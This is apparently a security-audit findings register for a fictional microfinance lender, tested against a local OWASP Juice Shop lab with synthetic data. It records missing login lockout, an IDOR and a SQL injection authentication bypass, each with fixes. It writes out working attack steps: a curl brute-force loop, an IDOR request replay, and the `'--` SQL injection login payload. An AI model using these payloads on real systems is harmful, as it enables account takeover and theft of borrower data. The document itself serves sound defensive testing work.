# 06 — Findings Register & Evidence Pack Index

| Document Control | Value |
| :--- | :--- |
| **Document ID** | `GRC-FR-001` |
| **Version** | `1.0` |
| **Standard Alignment** | ISO/IEC 27001:2022 (`A.8.29`, `A.8.15`, `A.8.34`, `A.5.33`) & NIST CSF 2.0 (`ID.RA-01`, `PR.AA-03`, `PR.AA-05`, `PR.PS-06`) |
| **Client / Case Study** | Ezitech — Industry Case Study `CS-501` (Fictional Microfinance Lender) |
| **Prepared By** | Md Ashikur Rahman |
| **Date** | 26 December 2026 |
| **Parent Documents** | [`02-test-plan.md`](02-test-plan.md) (`GRC-TP-001`), [`04-control-mapping-matrix.md`](04-control-mapping-matrix.md) (`GRC-CMM-001`), [`05-risk-register.md`](05-risk-register.md) (`GRC-RR-001`) |
| **Companion Export** | [`06-findings-register.csv`](06-findings-register.csv) |
| **Lab & Data Declaration** | All HTTP captures and log excerpts under `evidence/` are **synthetic, sample lab-format artifacts** modeled on local **OWASP Juice Shop (`http://127.0.0.1:3000`)** and **PortSwigger Web Security Academy** labs using **100% synthetic data** (`borrower_a@lab.local`, `borrower_b@lab.local`, `admin@lab.local`). No real lender, live server, or real borrower PII was ever touched. |

---

## 1. Findings Register Summary Table

| Finding ID | Title | Module / Test | Mapped Control (`CM` / ISO / NIST) | Mapped Risk (`R-XX`) | Attacker-Gain Tier | HTTP Capture File | Proving Log File | Status |
| :---: | :--- | :--- | :--- | :---: | :---: | :--- | :--- | :---: |
| **`F-01`** | **Missing Failed-Login Rate Limiting / Lockout (Brute-Force Pattern)** | `MOD-01` / `TP-01` | `CM-01` (`A.8.5` / `PR.AA-03`) | `R-09` *(Rank 9)* | Tier 3 — Account Takeover | [`evidence/MOD-01/TP-01_brute-force_http_capture.txt`](../evidence/MOD-01/TP-01_brute-force_http_capture.txt) | [`evidence/MOD-01/TP-01_brute-force_auth_log.txt`](../evidence/MOD-01/TP-01_brute-force_auth_log.txt) | **Open** |
| **`F-02`** | **Horizontal IDOR Exposing Another Borrower's Loan & PII Record** | `MOD-02` / `TP-03` | `CM-04` (`A.5.15` / `PR.AA-05`) | `R-04` *(Rank 4)* | Tier 2 — Bulk PII Extraction | [`evidence/MOD-02/TP-03_idor-horizontal_http_capture.txt`](../evidence/MOD-02/TP-03_idor-horizontal_http_capture.txt) | [`evidence/MOD-02/TP-03_idor-horizontal_access_log.txt`](../evidence/MOD-02/TP-03_idor-horizontal_access_log.txt) | **Open** |
| **`F-03`** | **SQL Injection Authentication Bypass & Verbose SQL Error Exposure** | `MOD-03` / `TP-05` | `CM-07` (`A.8.28` / `PR.PS-06`) | `R-02` *(Rank 2)* | Tier 1 — Full Platform / Fraud | [`evidence/MOD-03/TP-05_sqli-login_http_capture.txt`](../evidence/MOD-03/TP-05_sqli-login_http_capture.txt) | [`evidence/MOD-03/TP-05_sqli-login_app_log.txt`](../evidence/MOD-03/TP-05_sqli-login_app_log.txt) | **Open** |

*(Cross-scenario audit log excerpt combining all three findings for single-command `grep`/`awk` verification: [`evidence/MOD-05/TP-08_combined-audit-log_excerpt.txt`](../evidence/MOD-05/TP-08_combined-audit-log_excerpt.txt).)*

---

## 2. Detailed Evidence-Backed Findings

### Finding `F-01`: Missing Failed-Login Rate Limiting / Lockout (Brute-Force Pattern)

| Field | Detail |
| :--- | :--- |
| **Control & Risk Link** | `CM-01` (`ISO 27001 A.8.5`, `NIST PR.AA-03`) · **`R-09`** *(Rank 9 — Tier 3 Account Takeover)* |
| **Asset at Stake** | Borrower login credentials gating access to national IDs, bank details, and repayment history |
| **Evidence Files** | [`TP-01_brute-force_http_capture.txt`](../evidence/MOD-01/TP-01_brute-force_http_capture.txt) · [`TP-01_brute-force_auth_log.txt`](../evidence/MOD-01/TP-01_brute-force_auth_log.txt) |
| **Remediation Owner & Target** | Backend Dev B · `12 Feb 2027` |

**Exact Request / Response (Attempt 6 of 6 — No Throttling):**
```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json

{"email":"borrower_a@lab.local","password":"WrongPass6"}

HTTP/1.1 401 Unauthorized
Date: Sat, 26 Dec 2026 09:14:10 GMT
Content-Type: text/html; charset=utf-8

Invalid email or password.
```

**Proving Log Lines:**
```text
2026-12-26T09:14:02.120Z WARN  auth_service event=login_failed actor="borrower_a@lab.local" src_ip="127.0.0.1" method="POST" path="/rest/user/login" status=401 reason="invalid_credentials" attempt_window_10s=1 lockout_triggered=false
2026-12-26T09:14:10.493Z WARN  auth_service event=login_failed actor="borrower_a@lab.local" src_ip="127.0.0.1" method="POST" path="/rest/user/login" status=401 reason="invalid_credentials" attempt_window_10s=6 lockout_triggered=false
2026-12-26T09:14:10.495Z INFO  alert_service event=threshold_check rule="failed_login_spike" threshold_configured=false alert_sent=false
```

**Reproducible Steps (Stranger Can Follow on Local OWASP Juice Shop):**
1. Start OWASP Juice Shop locally at `http://127.0.0.1:3000` (e.g., `docker run --rm -p 3000:3000 bkimminich/juice-shop`).
2. Send 6 consecutive wrong-password login requests within 10 seconds using `curl` (or Burp Suite Community Repeater/Intruder):
   ```bash
   for i in 1 2 3 4 5 6; do
     curl -s -o /dev/null -w "Attempt $i -> HTTP %{http_code}\n" \
       -X POST http://127.0.0.1:3000/rest/user/login \
       -H "Content-Type: application/json" \
       -d "{\"email\":\"borrower_a@lab.local\",\"password\":\"WrongPass$i\"}"
   done
   ```
3. **Observed result (Fail):** Every attempt returns `HTTP 401` with no `HTTP 429 Too Many Requests`, no `Retry-After` header, and no lockout.
4. **Fix & Re-test Pass Criteria:** Add per-IP/per-account rate limiting and progressive lockout after 5 failed attempts; re-running step 2 returns `HTTP 429` or temporary lockout and triggers a monitoring alert.

---

### Finding `F-02`: Horizontal IDOR Exposing Another Borrower's Loan & PII Record

| Field | Detail |
| :--- | :--- |
| **Control & Risk Link** | `CM-04` (`ISO 27001 A.5.15`, `NIST PR.AA-05`) · **`R-04`** *(Rank 4 — Tier 2 Bulk PII Extraction)* |
| **Asset at Stake** | Other borrowers' national IDs, bank account numbers, loan balances, and repayment histories |
| **Evidence Files** | [`TP-03_idor-horizontal_http_capture.txt`](../evidence/MOD-02/TP-03_idor-horizontal_http_capture.txt) · [`TP-03_idor-horizontal_access_log.txt`](../evidence/MOD-02/TP-03_idor-horizontal_access_log.txt) |
| **Remediation Owner & Target** | Backend Dev A · `22 Jan 2027` |

**Exact Request / Response (`borrower_a` Reads `borrower_b`'s Loan Record):**
```http
GET /api/loans/1002 HTTP/1.1
Host: 127.0.0.1:3000
Authorization: Bearer <SYNTHETIC_JWT_BORROWER_A_REDACTED>
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{
  "loan_id": 1002,
  "owner_user_id": 102,
  "borrower_name": "Borrower B (Synthetic)",
  "national_id_masked": "SYN-NID-000102",
  "bank_account": "SYN-BANK-8800102",
  "repayment_status": "overdue_14d",
  "balance_due_bdt": 34000
}
```

**Proving Log Lines:**
```text
2026-12-26T09:22:14.205Z INFO  api_gateway event=resource_read actor_id=101 actor_email="borrower_a@lab.local" src_ip="127.0.0.1" method="GET" path="/api/loans/1001" resource_owner_id=101 status=200 ownership_check="skipped"
2026-12-26T09:22:19.482Z WARN  api_gateway event=resource_read actor_id=101 actor_email="borrower_a@lab.local" src_ip="127.0.0.1" method="GET" path="/api/loans/1002" resource_owner_id=102 status=200 ownership_check="skipped" cross_account_read=true
2026-12-26T09:22:22.110Z WARN  api_gateway event=resource_read actor_id=101 actor_email="borrower_a@lab.local" src_ip="127.0.0.1" method="GET" path="/api/loans/1003" resource_owner_id=103 status=200 ownership_check="skipped" cross_account_read=true
```

**Reproducible Steps (Stranger Can Follow on Local Lab / PortSwigger Access Control Lab):**
1. Register or log in as two separate synthetic accounts (`borrower_a` and `borrower_b`) in your local lab (or use PortSwigger's free *"User ID controlled by request parameter"* / OWASP Juice Shop `/rest/basket/{id}` IDOR lab).
2. Capture `borrower_a`'s valid bearer token/cookie in Burp Suite Community or browser DevTools while viewing `borrower_a`'s own record (`1001`).
3. Replay the exact request with the ID changed to `borrower_b`'s record (`1002`) while keeping `borrower_a`'s token:
   ```bash
   curl -i http://127.0.0.1:3000/api/loans/1002 \
     -H "Authorization: Bearer <TOKEN_FOR_BORROWER_A>"
   ```
4. **Observed result (Fail):** Server returns `HTTP 200 OK` with `owner_user_id: 102` (another borrower's synthetic data).
5. **Fix & Re-test Pass Criteria:** Enforce `record.owner_user_id == session.user_id` server-side and consider non-sequential UUIDs; re-running step 3 returns `HTTP 403 Forbidden` or `404 Not Found`.

---

### Finding `F-03`: SQL Injection Authentication Bypass & Verbose SQL Error Exposure

| Field | Detail |
| :--- | :--- |
| **Control & Risk Link** | `CM-07` (`ISO 27001 A.8.28`, `NIST PR.PS-06`) · **`R-02`** *(Rank 2 — Tier 1 Full Platform / Fraud)* |
| **Asset at Stake** | Entire 40,000-borrower database (national IDs, bank details, repayment history) and admin login |
| **Evidence Files** | [`TP-05_sqli-login_http_capture.txt`](../evidence/MOD-03/TP-05_sqli-login_http_capture.txt) · [`TP-05_sqli-login_app_log.txt`](../evidence/MOD-03/TP-05_sqli-login_app_log.txt) |
| **Remediation Owner & Target** | Backend Lead · `15 Jan 2027` |

**Exact Request / Response (Step 2 — Benign Boolean Auth-Bypass Probe):**
```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json

{"email":"admin@lab.local'--","password":"invalid_password"}

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{
  "authentication": {
    "token": "<SYNTHETIC_ADMIN_JWT_REDACTED>",
    "bid": 1,
    "umail": "admin@lab.local"
  }
}
```

**Proving Log Lines:**
```text
2026-12-26T09:31:04.018Z ERROR db_client event=query_failed endpoint="/rest/user/login" src_ip="127.0.0.1" driver="sqlite3" error="SQLITE_ERROR: near ''' syntax error" query_type="raw_string_concat" status=500
2026-12-26T09:31:12.441Z WARN  auth_service event=login_success endpoint="/rest/user/login" src_ip="127.0.0.1" matched_user="admin@lab.local" role="admin" input_email_raw="admin@lab.local'--" query_type="raw_string_concat" password_verified=false status=200
```

**Reproducible Steps (Stranger Can Follow on Local OWASP Juice Shop):**
1. Start OWASP Juice Shop locally at `http://127.0.0.1:3000`.
2. Send a harmless single-quote syntax probe to detect raw SQL concatenation:
   ```bash
   curl -i -X POST http://127.0.0.1:3000/rest/user/login \
     -H "Content-Type: application/json" \
     -d '{"email":"'\''","password":"x"}'
   ```
   Observe the `HTTP 500` response leaking `SQLITE_ERROR` and the raw `SELECT * FROM Users` query.
3. Send the non-destructive boolean comment payload with a wrong password:
   ```bash
   curl -i -X POST http://127.0.0.1:3000/rest/user/login \
     -H "Content-Type: application/json" \
     -d '{"email":"admin@lab.local'\''--","password":"invalid_password"}'
   ```
4. **Observed result (Fail):** Server returns `HTTP 200 OK` and issues a session token without verifying the password.
5. **Fix & Re-test Pass Criteria:** Replace all concatenated SQL strings with parameterized queries/prepared statements and suppress verbose DB errors; re-running steps 2–3 returns a generic `HTTP 401 Invalid credentials`.

---

## 3. Auditor Quick-Check Commands (`grep` / `awk`)

Run these from the repository root to verify all three finding patterns directly in the committed text logs:

```bash
# Count failed login attempts for F-01
grep "event=login_failed" evidence/MOD-01/TP-01_brute-force_auth_log.txt | wc -l

# Show cross-account IDOR reads (actor_id != resource_owner_id) for F-02
grep "cross_account_read=true" evidence/MOD-02/TP-03_idor-horizontal_access_log.txt

# Show SQLi error + unverified login bypass for F-03
grep -E "SQLITE_ERROR|password_verified=false" evidence/MOD-03/TP-05_sqli-login_app_log.txt

# Summarize finding counts from the combined audit log
grep -o 'finding="F-[0-9]*"' evidence/MOD-05/TP-08_combined-audit-log_excerpt.txt | sort | uniq -c
```

---

*Document History: `v1.0` — 26 December 2026 — Initial Task 4 findings register and synthetic lab evidence pack prepared by Md Ashikur Rahman.*
